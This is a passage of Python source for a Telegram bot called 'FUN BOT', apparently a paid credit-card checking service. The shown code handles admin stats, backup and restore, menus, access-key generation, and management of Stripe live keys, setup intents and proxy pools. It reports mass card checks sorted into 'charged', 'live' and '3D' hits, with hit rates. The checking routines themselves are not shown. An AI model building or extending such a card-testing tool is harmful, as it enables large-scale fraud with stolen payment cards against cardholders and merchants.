    users_with_proxies = sum(1 for p in user_proxies.values() if p.get("alive"))
    n_apis = len(STATE.get("apis", []))
    n_avs_apis = len(STATE.get("avs_apis", []))
    n_pks = len(STATE.get("avs_pks", []))
    n_sis = len(STATE.get("avs_setup_intents", []))
    n_keys = len(STATE.get("keys", {}))
    text = (
        f"🤖 <b>BOT OVERVIEW</b>  ·  v{VERSION}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🕐 Uptime → <b>{bot_uptime_str()}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 <b>Users</b>\n"
        f"Total → <b>{len(users)}</b>\n"
        f"With access → <b>{access_users}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ <b>Active Sessions</b>\n"
        f"Card check → <b>{active_card}</b>\n"
        f"AVS check → <b>{active_avs}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 <b>Lifetime Card Stats</b>\n"
        f"Sessions → <b>{total_sessions}</b>\n"
        f"Cards checked → <b>{total_cards:,}</b>\n"
        f"💎 Hits → <b>{total_hits}</b>\n"
        f"✅ Live → <b>{total_live}</b>\n"
        f"⛨ 3D → <b>{total_3d}</b>\n"
        f"📈 Hit rate → <b>{hit_rate}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🛡 <b>Lifetime AVS Stats</b>\n"
        f"Sessions → <b>{avs_sessions}</b>\n"
        f"Cards → <b>{avs_total:,}</b>\n"
        f"💎 Hits → <b>{avs_hits}</b>\n"
        f"⚡ Partial → <b>{avs_partial}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"📡 <b>Proxies</b>\n"
        f"Total saved → <b>{total_raw_p:,}</b>\n"
        f"Alive → <b>{total_alive_p:,}</b>\n"
        f"Users with proxies → <b>{users_with_proxies}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚙ <b>Configuration</b>\n"
        f"APIs → <b>{n_apis}</b>\n"
        f"AVS APIs → <b>{n_avs_apis}</b>\n"
        f"Stripe PKs → <b>{n_pks}</b>\n"
        f"Setup Intents → <b>{n_sis}</b>\n"
        f"Keys issued → <b>{n_keys}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━"
    )
    await m.reply(text)

@router.message(Command("vps"))
async def cmd_vps(m: Message):
    if not is_admin(m.from_user.id): return
    if not PSUTIL_OK:
        await m.reply("❌ psutil not installed. Add <code>psutil&gt;=5.9.0</code> to requirements.txt.")
        return
    try:
        cpu_cores = psutil.cpu_count(logical=True); cpu_phys = psutil.cpu_count(logical=False)
        cpu_pct = psutil.cpu_percent(interval=0.5)
        try: load1, load5, load15 = os.getloadavg()
        except: load1 = load5 = load15 = 0.0
        vm = psutil.virtual_memory()
        mem_total, mem_used, mem_avail, mem_pct = vm.total, vm.used, vm.available, vm.percent
        try:
            du = psutil.disk_usage("/")
            disk_total, disk_used, disk_free, disk_pct = du.total, du.used, du.free, du.percent
        except: disk_total = disk_used = disk_free = 0; disk_pct = 0
        try:
            net = psutil.net_io_counters()
            net_sent, net_recv = net.bytes_sent, net.bytes_recv
        except: net_sent = net_recv = 0
        up_secs = int(time.time() - psutil.boot_time())

        cf = max(0, min(20, int(cpu_pct / 5)))
        cpu_bar = "━" * cf + "░" * (20 - cf)
        mf = max(0, min(20, int(mem_pct / 5)))
        mem_bar = "━" * mf + "░" * (20 - mf)
        df = max(0, min(20, int(disk_pct / 5)))
        disk_bar = "━" * df + "░" * (20 - df)

        text = (
            f"🖥 <b>VPS DETAILS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"Host → <b>{platform.system()} {platform.machine()}</b>\n"
            f"Python → <b>{sys.version.split()[0]}</b>\n"
            f"Bot uptime → <b>{bot_uptime_str()}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"⚡ <b>CPU</b>\n"
            f"Cores → <b>{cpu_phys}c / {cpu_cores}t</b>\n"
            f"Usage → <b>{cpu_pct:.1f}%</b>\n"
            f"<code>{cpu_bar}</code>\n"
            f"Load → <b>{load1:.2f}, {load5:.2f}, {load15:.2f}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🧠 <b>Memory</b>\n"
            f"Total → <b>{human_size(mem_total)}</b>\n"
            f"Used → <b>{human_size(mem_used)} ({mem_pct:.1f}%)</b>\n"
            f"<code>{mem_bar}</code>\n"
            f"Free → <b>{human_size(mem_avail)}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"💾 <b>Disk (root)</b>\n"
            f"Total → <b>{human_size(disk_total)}</b>\n"
            f"Used → <b>{human_size(disk_used)} ({disk_pct:.1f}%)</b>\n"
            f"<code>{disk_bar}</code>\n"
            f"Free → <b>{human_size(disk_free)}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"📡 <b>Network</b>\n"
            f"↑ Sent → <b>{human_size(net_sent)}</b>\n"
            f"↓ Recv → <b>{human_size(net_recv)}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🕐 System uptime → <b>{human_duration(up_secs)}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━"
        )
        await m.reply(text)
    except Exception as e:
        log.exception("vps command failed")
        await m.reply(f"❌ VPS stats error: <code>{e}</code>")

# ═══════════════════════════════════════════════════════════════
# BACKUP / RESTORE
# ═══════════════════════════════════════════════════════════════
def build_backup_payload() -> dict:
    return {
        "bot": "FUN BOT", "version": 15,
        "exported_at": datetime.utcnow().isoformat() + "Z",
        "admin_id": ADMIN_ID,
        "state": {
            "apis": STATE.get("apis", []),
            "avs_apis": STATE.get("avs_apis", []),
            "avs_pks": STATE.get("avs_pks", []),
            "avs_setup_intents": STATE.get("avs_setup_intents", []),
            "keys": STATE.get("keys", {}),
            "user_proxies": STATE.get("user_proxies", {}),
            "welcome_image": STATE.get("welcome_image"),
            "admin_gc": STATE.get("admin_gc"),
            "public_gc": STATE.get("public_gc"),
            "users": STATE.get("users", {}),
        },
    }

@router.message(Command("backup"))
async def cmd_backup(m: Message):
    if not is_admin(m.from_user.id): return
    payload = build_backup_payload()
    blob = json.dumps(payload, indent=2).encode("utf-8")
    stamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S")
    up = payload["state"].get("user_proxies", {})
    total_p = sum(len(x.get("alive", [])) for x in up.values())
    summary = (f"💾 <b>Backup</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
               f"APIs → <b>{len(payload['state']['apis'])}</b>\n"
               f"AVS APIs → <b>{len(payload['state']['avs_apis'])}</b>\n"
               f"Stripe PKs → <b>{len(payload['state']['avs_pks'])}</b>\n"
               f"Setup Intents → <b>{len(payload['state']['avs_setup_intents'])}</b>\n"
               f"Keys → <b>{len(payload['state']['keys'])}</b>\n"
               f"Users → <b>{len(payload['state']['users'])}</b>\n"
               f"Alive proxies (all users) → <b>{total_p}</b>\n"
               f"Admin GC → <code>{payload['state']['admin_gc'] or '—'}</code>\n"
               f"Public GC → <code>{payload['state']['public_gc'] or '—'}</code>")
    await m.answer_document(document=BufferedInputFile(blob, filename=f"funbot_backup_{stamp}.json"),
                            caption=summary, parse_mode=ParseMode.HTML)

@router.message(Command("restore"))
async def cmd_restore(m: Message):
    if not is_admin(m.from_user.id): return
    if not m.reply_to_message or not m.reply_to_message.document:
        await m.reply("Reply to backup JSON with <code>/restore</code>"); return
    doc = m.reply_to_message.document
    if not doc.file_name or not doc.file_name.endswith(".json"):
        await m.reply("Must be .json."); return
    try:
        file = await bot.get_file(doc.file_id)
        content = await bot.download_file(file.file_path)
        data = json.loads(content.read().decode("utf-8"))
    except Exception as e: await m.reply(f"Failed: <code>{e}</code>"); return
    if not isinstance(data, dict) or "state" not in data: await m.reply("Invalid backup."); return
    st = data["state"]
    if not isinstance(st, dict): await m.reply("Corrupt."); return

    restored = []
    for field, expected in [("apis", list), ("avs_apis", list),
                             ("avs_pks", list), ("avs_setup_intents", list),
                             ("keys", dict), ("user_proxies", dict),
                             ("users", dict)]:
        if field in st and isinstance(st[field], expected):
            STATE[field] = st[field]; restored.append(f"{field}({len(st[field])})")
    if "welcome_image" in st: STATE["welcome_image"] = st["welcome_image"]
    if "admin_gc" in st: STATE["admin_gc"] = st["admin_gc"]
    if "public_gc" in st: STATE["public_gc"] = st["public_gc"]
    save_state()
    await m.reply(f"✅ <b>Restore complete</b>\nRestored: {', '.join(restored) or 'nothing'}")

# ═══════════════════════════════════════════════════════════════
# CALLBACKS
# ═══════════════════════════════════════════════════════════════
@router.callback_query(F.data == "menu_profile")
async def cb_profile(c: CallbackQuery):
    uid = c.from_user.id
    info = STATE["users"].get(str(uid), {})
    pool = get_user_proxies(uid)
    text = (f"👤 <b>Profile</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆔 ID: <code>{uid}</code>\n"
            f"🔑 Access: <b>{'✅ Yes' if info.get('access') else '❌ No'}</b>\n"
            f"🗝 Key: <code>{info.get('key') or '—'}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"📡 Your Proxies → <b>{len(pool.get('alive', []))}</b> alive / <b>{len(pool.get('raw', []))}</b> raw\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 APIs → <b>{len(STATE.get('apis', []))}</b>\n"
            f"🛡 AVS APIs → <b>{len(STATE.get('avs_apis', []))}</b>")
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_stats")
async def cb_stats(c: CallbackQuery):
    stats = STATE["user_stats"].get(str(c.from_user.id))
    avs_stats = STATE["avs_user_stats"].get(str(c.from_user.id))
    if not stats and not avs_stats:
        text = "📊 <b>Your Stats</b>\n━━━━━━━━━━━━━━━━━━━━━\nNo sessions yet."
    else:
        lines = ["📊 <b>Your Stats</b>", "━━━━━━━━━━━━━━━━━━━━━"]
        if stats:
            total = stats.get("total_cards", 0); hits = stats.get("total_hits", 0)
            rate = f"{hits / total * 100:.2f}%" if total else "—"
            lines += [f"🔍 Sessions → <b>{stats.get('sessions', 0)}</b>",
                      f"📊 Cards → <b>{total:,}</b>",
                      f"💎 Hits → <b>{hits}</b>",
                      f"✅ Live → <b>{stats.get('total_live', 0)}</b>",
                      f"⛨ 3D → <b>{stats.get('total_3d', 0)}</b>",
                      f"📈 Hit rate → <b>{rate}</b>",
                      f"🏆 Best → <b>{stats.get('best_session_hits', 0)}</b> hits"]
        if avs_stats:
            lines += ["", "🛡 <b>AVS</b>",
                      f"Sessions → <b>{avs_stats.get('sessions', 0)}</b>",
                      f"Cards → <b>{avs_stats.get('total', 0):,}</b>",
                      f"💎 Hits → <b>{avs_stats.get('hits', 0)}</b>",
                      f"⚡ Partial → <b>{avs_stats.get('partial', 0)}</b>"]
        text = "\n".join(lines)
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_commands")
async def cb_commands(c: CallbackQuery):
    text = (f"📖 <b>Commands</b>  ·  v{VERSION}\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>🔍 Checking</b>\n"
            f"/sh — single or reply\n/msh — mass (reply or paste)\n"
            f"/avs — single AVS\n/mavs — mass AVS\n"
            f"<b>📡 Proxies</b>\n"
            f"/proxy — add personal\n/chkpxy — validate\n/rmpxy — remove\n/myproxies — view\n"
            f"<b>📊 Info</b>\n"
            f"/stats — your stats\n/session — running\n/files — last files\n/top — top hits\n"
            f"<b>💬 Feedback</b>\n/fb — submit\n"
            f"<b>⚙ Session</b>\n/stop — stop\n"
            f"<b>🔑 Access</b>\n/redeem — key")
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_pricing")
async def cb_pricing(c: CallbackQuery):
    await c.message.edit_text("⭐ <b>Pricing</b>\n━━━━━━━━━━━━━━━━━━━━━\n📦 Contact admin for plans.\n🖋 Dev → Not found",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                  [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
                              ]))
    await c.answer()

@router.callback_query(F.data == "menu_dev")
async def cb_dev(c: CallbackQuery):
    await c.message.edit_text("🛡 <b>Dev</b>\n━━━━━━━━━━━━━━━━━━━━━\n<i>Not found.</i>",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                  [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
                              ]))
    await c.answer()

@router.callback_query(F.data == "menu_support")
async def cb_support(c: CallbackQuery):
    await c.message.edit_text("💬 <b>Support</b>\n━━━━━━━━━━━━━━━━━━━━━\n<i>Contact admin.</i>",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                  [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
                              ]))
    await c.answer()

@router.callback_query(F.data == "menu_back")
async def cb_back(c: CallbackQuery):
    uid = c.from_user.id
    try:
        if c.message.photo:
            await c.message.edit_caption(caption=welcome_text(), reply_markup=welcome_kb(uid))
        else: await c.message.edit_text(welcome_text(), reply_markup=welcome_kb(uid))
    except Exception:
        await c.message.answer(welcome_text(), reply_markup=welcome_kb(uid))
    await c.answer()

@router.callback_query(F.data == "close")
async def cb_close(c: CallbackQuery):
    try: await c.message.delete()
    except Exception: pass
    await c.answer()

@router.callback_query(F.data == "sess_stop")
async def cb_sess_stop(c: CallbackQuery):
    sess = SESSIONS.get(c.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True; await c.answer("⏹ Stopping — files will follow...")
    else: await c.answer("Nothing running.")

@router.callback_query(F.data == "avs_stop")
async def cb_avs_stop(c: CallbackQuery):
    sess = AVS_SESSIONS.get(c.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True; await c.answer("⏹ Stopping AVS...")
    else: await c.answer("Nothing running.")

@router.callback_query(F.data.startswith("sess_"))
async def cb_sess_view(c: CallbackQuery):
    sess = SESSIONS.get(c.from_user.id)
    if not sess: await c.answer("No active session."); return
    data = c.data; attempts_map = sess.get("attempt_map", {})
    results = [r for card, r in sess.get("results", {}).items()
               if is_final(r, attempts_map.get(card, 1))]
    if data == "sess_all": group, label = results, "All"
    elif data == "sess_charged": group = [r for r in results if r["category"] == "CHARGED"]; label = "Charged"
    elif data == "sess_approved": group = [r for r in results if r["category"] in ("CHARGED", "LIVE")]; label = "Approved"
    else: await c.answer(); return
    if not group: await c.answer(f"No {label} cards yet."); return
    lines = [f"<b>{label} ({len(group)})</b>", ""]
    for r in group[:40]:
        lines.append(f"<code>{r['card']}</code> → {r['response']}")
    text = "\n".join(lines)
    if len(text) > 3800: text = text[:3800] + "\n..."
    await c.message.answer(text); await c.answer()

@router.callback_query(F.data.startswith("avs_"))
async def cb_avs_view(c: CallbackQuery):
    sess = AVS_SESSIONS.get(c.from_user.id)
    if not sess: await c.answer("No AVS session."); return
    data = c.data; attempts_map = sess.get("attempt_map", {})
    results = [r for card, r in sess.get("results", {}).items()
               if not avs_needs_retry(r, attempts_map.get(card, 1))]
    if data == "avs_all": group, label = results, "All"
    elif data == "avs_hit": group = [r for r in results if r.get("category") == "HIT"]; label = "Hit"
    elif data == "avs_partial": group = [r for r in results if r.get("category") == "PARTIAL"]; label = "Partial"
    else: await c.answer(); return
    if not group: await c.answer(f"No {label} cards yet."); return
    lines = [f"<b>{label} ({len(group)})</b>", ""]
    for r in group[:40]:
        lines.append(f"<code>{r['card']}</code> → AVS:{r.get('avs','U')} CVV:{r.get('cvv','U')}")
    text = "\n".join(lines)
    if len(text) > 3800: text = text[:3800] + "\n..."
    await c.message.answer(text); await c.answer()

@router.callback_query(F.data.startswith("fb_"))
async def cb_fb(c: CallbackQuery):
    if c.data.startswith("fb_approve_"): await admin_review_fb(c, approve=True)
    elif c.data.startswith("fb_reject_"): await admin_review_fb(c, approve=False)
    else: await c.answer()

@router.callback_query(F.data == "admin_panel")
async def cb_admin_panel(c: CallbackQuery):
    if not is_admin(c.from_user.id): await c.answer("Not available.", show_alert=False); return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔑 Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="📋 List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="🌐 Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="📋 List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="🛡 Add AVS API", callback_data="admin_addavsapi"),
         InlineKeyboardButton(text="📋 List AVS APIs", callback_data="admin_listavsapi")],
        [InlineKeyboardButton(text="🔐 Add PK", callback_data="admin_addavspk"),
         InlineKeyboardButton(text="📋 List PKs", callback_data="admin_listavspk")],
        [InlineKeyboardButton(text="🔧 Add SI", callback_data="admin_addavssi"),
         InlineKeyboardButton(text="📋 List SIs", callback_data="admin_listavssi")],
        [InlineKeyboardButton(text="🚀 Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="🌐 Set Public GC", callback_data="admin_setpublicgc")],
        [InlineKeyboardButton(text="🖼 Set Image", callback_data="admin_setimage"),
         InlineKeyboardButton(text="👥 Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="💾 Backup", callback_data="admin_backup")],
        [InlineKeyboardButton(text="✖ Close", callback_data="close")],
    ])
    try: await c.message.edit_text("⚙ <b>Admin Panel</b>", reply_markup=kb)
    except Exception: await c.message.answer("⚙ <b>Admin Panel</b>", reply_markup=kb)
    await c.answer()

@router.callback_query(F.data == "admin_genkey")
async def cb_admin_genkey(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    k = gen_key(); STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
    save_state(); await c.message.answer(f"🔑 <code>{k}</code>"); await c.answer()

@router.callback_query(F.data == "admin_listkeys")
async def cb_admin_listkeys(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    keys = STATE.get("keys", {})
    if not keys: await c.answer("No keys."); return
    lines = [f"{'✅' if v.get('used') else '🟢'} <code>{k}</code>" for k, v in list(keys.items())[-30:]]
    await c.message.answer("🔑 <b>Keys</b>\n" + "\n".join(lines)); await c.answer()

@router.callback_query(F.data == "admin_addapi")
async def cb_admin_addapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addapi https://endpoint.url/</code>"); await c.answer()

@router.callback_query(F.data == "admin_listapis")
async def cb_admin_listapis(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    if not STATE["apis"]: await c.answer("No APIs."); return
    await c.message.answer("🌐 <b>APIs</b>\n" + "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])))
    await c.answer()

@router.callback_query(F.data == "admin_addavsapi")
async def cb_admin_addavsapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addavsapi https://avs-endpoint/</code>"); await c.answer()

@router.callback_query(F.data == "admin_listavsapi")
async def cb_admin_listavsapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    if not STATE.get("avs_apis"): await c.answer("No AVS APIs."); return
    await c.message.answer("🛡 <b>AVS APIs</b>\n" + "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["avs_apis"])))
    await c.answer()

@router.callback_query(F.data == "admin_addavspk")
async def cb_admin_addavspk(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addavspk pk_live_xxx</code>"); await c.answer()

@router.callback_query(F.data == "admin_listavspk")
async def cb_admin_listavspk(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    pks = STATE.get("avs_pks", [])
    if not pks: await c.answer("No PKs."); return
    lines = [f"{i+1}. <code>{pk[:24]}...{pk[-6:]}</code>" for i, pk in enumerate(pks)]
    await c.message.answer("🔐 <b>PKs</b>\n" + "\n".join(lines)); await c.answer()

@router.callback_query(F.data == "admin_addavssi")
async def cb_admin_addavssi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addavssi si_xxx:secret_yyy</code>"); await c.answer()

@router.callback_query(F.data == "admin_listavssi")
async def cb_admin_listavssi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    sis = STATE.get("avs_setup_intents", [])
    if not sis: await c.answer("No setup intents."); return
    lines = [f"{i+1}. <code>{si.split(':')[0]}...</code>" for i, si in enumerate(sis)]
    await c.message.answer("🔧 <b>Setup Intents</b>\n" + "\n".join(lines)); await c.answer()

@router.callback_query(F.data == "admin_setgc")
async def cb_admin_setgc(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/laudapromax -100xxxxxxxxxx</code>"); await c.answer()

@router.callback_query(F.data == "admin_setpublicgc")
async def cb_admin_setpublicgc(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/setpublicgc -100xxxxxxxxxx</code>"); await c.answer()

@router.callback_query(F.data == "admin_setimage")
async def cb_admin_setimage(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Reply to photo with <code>/setimage</code>"); await c.answer()

@router.callback_query(F.data == "admin_users")
async def cb_admin_users(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    users = STATE.get("users", {})
    if not users: await c.answer("No users."); return
    await c.message.answer("👥 <b>Users</b>\n" + "\n".join(
        f"{'✅' if info.get('access') else '❌'} <code>{uid}</code>"
        for uid, info in list(users.items())[:50]))
    await c.answer()

@router.callback_query(F.data == "admin_backup")
async def cb_admin_backup(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    payload = build_backup_payload()
    blob = json.dumps(payload, indent=2).encode("utf-8")
    stamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S")
    await c.message.answer_document(
        document=BufferedInputFile(blob, filename=f"funbot_backup_{stamp}.json"),
        caption="💾 <b>Backup</b> — reply with /restore to restore.", parse_mode=ParseMode.HTML)
    await c.answer()

# ═══════════════════════════════════════════════════════════════
# HEALTH & MAIN
# ═══════════════════════════════════════════════════════════════
async def health(request):
    return web.json_response({"status": "ok", "version": VERSION,
                              "uptime": int(time.time() - BOT_START_TIME)})

async def start_health_server():
    app = web.Application()
    app.router.add_get("/", health); app.router.add_get("/health", health)
    runner = web.AppRunner(app); await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT); await site.start()
    log.info(f"Health server on :{PORT}")

async def main():
    if not BOT_TOKEN: raise SystemExit("BOT_TOKEN env required")
    await start_health_server()
    log.info(f"FUN BOT v{VERSION} starting...")
    log.info(f"  Card APIs: {len(STATE.get('apis', []))} | AVS APIs: {len(STATE.get('avs_apis', []))}")
    log.info(f"  Stripe PKs: {len(STATE.get('avs_pks', []))} | SIs: {len(STATE.get('avs_setup_intents', []))}")
    log.info(f"  Concurrency: main={CONCURRENCY} retry={RETRY_CONCURRENCY} avs={AVS_CONCURRENCY}")
    log.info(f"  HTTP sessions: {NUM_HTTP_SESSIONS} · socks: {SOCKS_AVAILABLE} · psutil: {PSUTIL_OK}")
    await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())

if __name__ == "__main__":
    asyncio.run(main())
